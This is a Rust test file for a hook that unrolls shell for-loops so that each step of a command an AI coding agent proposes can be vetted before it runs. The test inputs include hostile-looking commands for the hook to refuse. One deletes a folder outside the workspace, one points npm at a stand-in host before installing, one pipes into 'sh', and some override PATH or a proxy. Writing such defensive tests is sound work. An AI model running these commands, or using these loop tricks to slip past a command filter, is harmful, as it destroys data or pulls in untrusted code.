use crate::pretool::for_loop_unroll::unroll;
use crate::pretool::workspace_contained_tests::{controls, reason, workspace};

const ALLOWED: &str = "native_exact_safe_command";

/// The answer to `command`, whatever reason it carries.
fn action(command: &str, cwd: &std::path::Path) -> String {
    crate::pretool::evaluate_pre_tool_envelope_with_context(
        "claude-code",
        "PreToolUse",
        &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
        Some(&controls()),
        None,
        Some("/Users/nobody"),
        cwd.to_str(),
    )
    .minimum_action
}

#[test]
fn a_loop_that_names_parts_of_its_word_is_judged_as_the_steps_it_runs() {
    let ws = workspace("loop-literal-names", true);
    std::fs::create_dir_all(ws.join("docs")).unwrap();
    std::fs::write(ws.join("docs/a.md"), "about\n").unwrap();
    std::fs::write(ws.join("docs/b.md"), "about\n").unwrap();
    for looped in [
        r#"for p in 11:a 12:b; do n="${p%%:*}"; echo "$n"; done"#,
        r#"for p in 11:a 12:b; do n=${p%%:*}; r=${p##*:}; echo "$n $r"; done"#,
        r#"for p in docs/a.md docs/b.md; do b=${p##*/}; echo "$b"; done"#,
        r#"for n in 11 12; do echo "$n"; printf "\n"; done"#,
    ] {
        assert_eq!(
            reason("claude-code", looped, &ws, true),
            ALLOWED,
            "{looped}"
        );
    }
    for looped in [
        "for p in a:docs; do d=${p##*:}; rm -rf ../$d; done",
        "for p in a:../../x; do d=${p##*:}; echo hi > $d; done",
        "for p in http://a.example/x; do npm_config_registry=$p; npm install; done",
        "for p in a:sh; do n=${p##*:}; cat docs/a.md | $n; done",
    ] {
        assert_ne!(action(looped, &ws), "allow", "{looped}");
    }
    let _ = std::fs::remove_dir_all(&ws);
}

#[test]
fn a_name_given_a_plain_value_is_written_out_where_it_is_read() {
    for (looped, unrolled) in [
        (
            r#"for p in 11:a 12:b; do n="${p%%:*}"; echo "$n"; done"#,
            r#"n="11"; echo "11"; n="12"; echo "12""#,
        ),
        (
            r#"for p in 11 12; do n=$p; echo "$n>"; done"#,
            r#"n=11; echo "11>"; n=12; echo "12>""#,
        ),
        (
            "for p in 11:a 12:b; do n=${p%%:*}; r=${p##*:}; echo \"$n $r\"; done",
            "n=11; r=a; echo \"11 a\"; n=12; r=b; echo \"12 b\"",
        ),
        (
            "for p in docs/a.md docs/b.md; do b=${p##*/}; head -3 notes/${b}.txt; done",
            "b=a.md; head -3 notes/a.md.txt; b=b.md; head -3 notes/b.md.txt",
        ),
        (
            "for p in a b; do n=\"$p\"; m=x-$n; n='c'; echo \"$n $m\"; done",
            "n=\"a\"; m=x-a; n='c'; echo \"c x-a\"; n=\"b\"; m=x-b; n='c'; echo \"c x-b\"",
        ),
        (
            "for p in a b; do n=5 && echo $n $p; done",
            "n=5 && echo 5 a; n=5 && echo 5 b",
        ),
    ] {
        assert_eq!(unroll(looped).as_deref(), Some(unrolled), "{looped}");
    }
}

/// The value written out is the one a removal would run with, so the proofs
/// see the folder it names.
#[test]
fn a_removal_is_written_out_with_the_folder_it_names() {
    assert_eq!(
        unroll("for p in a:docs; do d=${p##*:}; rm -rf ../$d; done").as_deref(),
        Some("d=docs; rm -rf ../docs")
    );
}

#[test]
fn a_value_the_list_cannot_vouch_for_keeps_the_loop() {
    for looped in [
        // The assignment may not run, or may run again.
        "for p in a b; do if test -f x; then n=5; fi; echo $n $p; done",
        "for p in a b; do false && n=5; echo $n $p; done",
        "for p in a b; do true || n=5; echo $n $p; done",
        "for p in a b; do (n=5); echo $n $p; done",
        // Something later changes the name.
        "for p in a b; do n=5; read n; echo $n $p; done",
        "for p in a b; do n=5; export n=6; echo $n $p; done",
        "for p in a b; do n=5; printf -v n x; echo $n $p; done",
        "for p in a b; do n=5; { n=6; }; echo $n $p; done",
        "for p in a b; do n=5; false && n=6; echo $n $p; done",
        "for p in a b; do n=5; n+=6; echo $n $p; done",
        "for p in a b; do n=5; n=$(cat x); echo $n $p; done",
        "for p in a b; do n=$(cat x); n=5; echo $n $p; done",
        // The name is read before it is given a value.
        "for p in a b; do echo $n; n=$p; done",
        // The shell sets `$_` itself, to the last word of each command.
        "for p in a b; do _=$p; echo docs/a.md; cat $_; done",
        // The name has an attribute that changes what it stores.
        "for p in a b; do declare -i n; n=010; echo $n $p; done",
        "for p in a b; do typeset -l n; n=A; echo $n $p; done",
        "for p in a b; do readonly n; n=A; echo $n $p; done",
        // The loop variable spells the name a builtin binds.
        "for p in n; do declare -i \"$p\"; n=010; echo $n; done",
        "for p in n; do n=5; read \"$p\"; echo $n; done",
        // A subscript is arithmetic, which may store into the name.
        "for p in a b; do n=5; test -v a[n=6]; echo $n $p; done",
        "for p in a b; do n=foo; test -v \"]\" -o -v a[n=6]; cat $n $p; done",
        "for p in a b; do n=foo; test -v 'a[n[0]=6]'; cat $n $p; done",
        // What a name holds is evaluated in turn.
        "for p in a b; do n=foo; m='n=6'; test -v 'a[m]'; cat $n $p; done",
        "for p in a b; do n=foo; test -\"v\" a\"[m]\"; cat $n $p; done",
        "for p in a b; do n=foo; echo $((m)); cat $n $p; done",
        // Names that steer the shell, and values that are not plain words.
        "for p in a b; do PATH=$p; ls $PATH; done",
        "for p in a b; do https_proxy=$p; echo $https_proxy; done",
        "for p in a b; do n=~/x; ls $n $p; done",
        "for p in a b; do n==ls; echo $n $p; done",
        "for p in a b; do n=; echo $n $p; done",
        "for p in a b; do n=\"x y\"; echo $n $p; done",
        // The name as a program, or a digit that would name a descriptor.
        "for p in a b; do n=ls; $n $p; done",
        "for p in a b; do n=2; echo x $n>log $p; done",
        "for p in a b; do n=2; echo x ${n}0>log $p; done",
        // `=` behind the read starts a program, not a setting.
        "for p in a b; do n=foo; x${n}=bar; echo $p; done",
        "for p in a b; do n=foo; x$n/y=bar ls $p; done",
        "for p in a b; do n=1; x$p=bar; echo $n; done",
        // A quoted copy of a spaced word would split where it is read bare.
        "for p in \"a b\"; do n=\"$p\"; cat $n; done",
        // A pattern the assignment would keep as text.
        "for p in *.md; do n=$p; cat $n; done",
    ] {
        assert_eq!(unroll(looped), None, "{looped}");
    }
}

/// `\n` in a format is not the loop name `n`.
#[test]
fn a_printf_that_only_prints_leaves_the_loop_name_alone() {
    for (looped, unrolled) in [
        (
            "for n in 1 2; do head -3 $n.md; printf \"\\n\"; done",
            "head -3 1.md; printf \"\\n\"; head -3 2.md; printf \"\\n\"",
        ),
        (
            "for n in 1 2; do printf '%-4s %s\\n' \"$n\" \"$(wc -l $n.md)\"; done",
            "printf '%-4s %s\\n' \"1\" \"$(wc -l 1.md)\"; printf '%-4s %s\\n' \"2\" \"$(wc -l 2.md)\"",
        ),
        (
            "for n in 1 2; do t=$(wc -l $n.md); printf '%s %s\\n' \"$n\" \"$t\"; done",
            "t=$(wc -l 1.md); printf '%s %s\\n' \"1\" \"$t\"; t=$(wc -l 2.md); printf '%s %s\\n' \"2\" \"$t\"",
        ),
    ] {
        assert_eq!(unroll(looped).as_deref(), Some(unrolled), "{looped}");
    }
}

#[test]
fn a_printf_that_may_assign_keeps_the_loop() {
    for looped in [
        "for n in a b; do printf -v n x; cat $n; done",
        "for n in a b; do printf \"-v\" n x; cat $n; done",
        "for n in a b; do printf 'ab%n' n; cat $n; done",
        "for n in a b; do printf 'ab%1$n' n; cat $n; done",
        "for n in a b; do printf '%d\\n' 'n=5'; cat $n; done",
        "for n in a b; do printf '%*s\\n' 'n=5' x; cat $n; done",
        "for n in a b; do printf \"$n\\n\" n; cat $n; done",
        "for n in a b; do printf '\\n'; printf -v n x; cat $n; done",
        "for n in a b; do true|printf -v n x; cat $n; done",
        "for n in a b; do builtin printf '\\n' n; cat $n; done",
    ] {
        assert_eq!(unroll(looped), None, "{looped}");
    }
}

/// Each value may repeat the one before it, so a few items double fast.
/// zsh ties these lowercase arrays to its search paths, so writing one changes
/// which program every later step runs. None of them is a kept word.
#[test]
fn a_name_the_shell_searches_by_is_never_a_kept_word() {
    for name in ["path", "fpath", "cdpath", "manpath", "module_path"] {
        for looped in [
            format!("for p in ./bin; do {name}=$p; echo \"${name}\"; cat README.md; done"),
            format!("for p in ./bin; do {name}=$(cat a); echo \"${name}\"; echo $p; done"),
        ] {
            assert_eq!(unroll(&looped), None, "{looped}");
        }
    }
    assert!(unroll("for p in ./bin; do place=$p; echo \"$place\"; cat README.md; done").is_some());
}

#[test]
fn values_that_keep_doubling_keep_the_loop() {
    let mut looped = String::from("for p in a b; do n0=$p$p");
    for step in 1..60 {
        let before = step - 1;
        looped.push_str(&format!("; n{step}=$n{before}$n{before}"));
    }
    looped.push_str("; echo $n59; done");
    assert_eq!(unroll(&looped), None);
}

/// zsh reads `$n:P` as the file `n` leads to once its links are followed, and
/// `$n[1]` as the first character of `n`.
#[test]
fn a_name_with_a_modifier_behind_it_keeps_the_loop() {
    for looped in [
        r#"for p in safe; do n=$p; cat "$n:P"; done"#,
        r#"for p in safe; do n=$p; cat $n:A; done"#,
        r#"for p in safe; do n=$p; cat "$n:h"; done"#,
        r#"for p in safe; do n=$p; cat "$n:s/safe/other/"; done"#,
        r#"for p in a; do n=$p; cat "$n[1]"; done"#,
        r#"for p in a; do n=$p; cat $n[1]; done"#,
        r#"for p in safe; do cat "$p:P"; done"#,
        r#"for p in safe; do cat $p:A; done"#,
        r#"for p in ordinary; do cat "$p[1]"; done"#,
        r#"for p in ordinary; do cat $p[1,2]; done"#,
        r#"for p in docs/safe; do cat "$p:t"; done"#,
        r#"for p in docs/safe; do cat $p:tests; done"#,
        r#"for p in docs/safe; do git diff --no-index a.md $p:t; done"#,
        r#"for p in docs/safe; do git show HEAD; cat $p:t; done"#,
        r#"for p in docs/safe; do git show HEAD > $p:t; done"#,
        r#"for c in a1 b2; do git show $c:A; done"#,
    ] {
        assert_eq!(unroll(looped), None, "{looped}");
    }
    for looped in [
        r#"for p in safe; do n=$p; echo "$n: done"; done"#,
        r#"for p in safe; do n=$p; echo "${n}:P"; done"#,
        r#"for p in safe; do n=$p; echo "$n:1"; done"#,
        r#"for c in a1 b2; do git show $c:notes.md; done"#,
        r#"for c in a1 b2; do git -C docs show $c:tests/a.md | head -3; done"#,
        r#"for p in safe; do cat "${p}[1]"; done"#,
        r#"for c in a1 b2; do git cat-file -p "$c:notes.md"; done"#,
    ] {
        assert!(unroll(looped).is_some(), "{looped}");
    }
}

/// A folder such as `/srv/pytest-1` holds the letters of `test`, and that
/// alone does not make the brackets of an `awk` program an array subscript.
#[test]
fn a_folder_with_test_in_its_name_is_not_the_test_command() {
    let looped = |program: &str| {
        format!(
            "for page in a.html b.html; do {program} \"$page\" | awk -F'[<>]' \
             '/<title>/{{print page \": \" $3; exit}}' page=\"$page\"; done"
        )
    };
    for program in [
        "cat",
        "/srv/pytest-1/bin/dump",
        "/srv/test/dump",
        "/srv/test-pages/dump",
    ] {
        assert!(unroll(&looped(program)).is_some(), "{program}");
    }
    for element in [
        "test a[n=6] -eq 1",
        "\"test\" a[n=6] -eq 1",
        "true;test a[n=6] -eq 1",
        "t\\est a[n=6] -eq 1",
    ] {
        let looped = format!("for p in a b; do n=$p; {element}; cat $n; done");
        assert_eq!(unroll(&looped), None, "{looped}");
    }
}
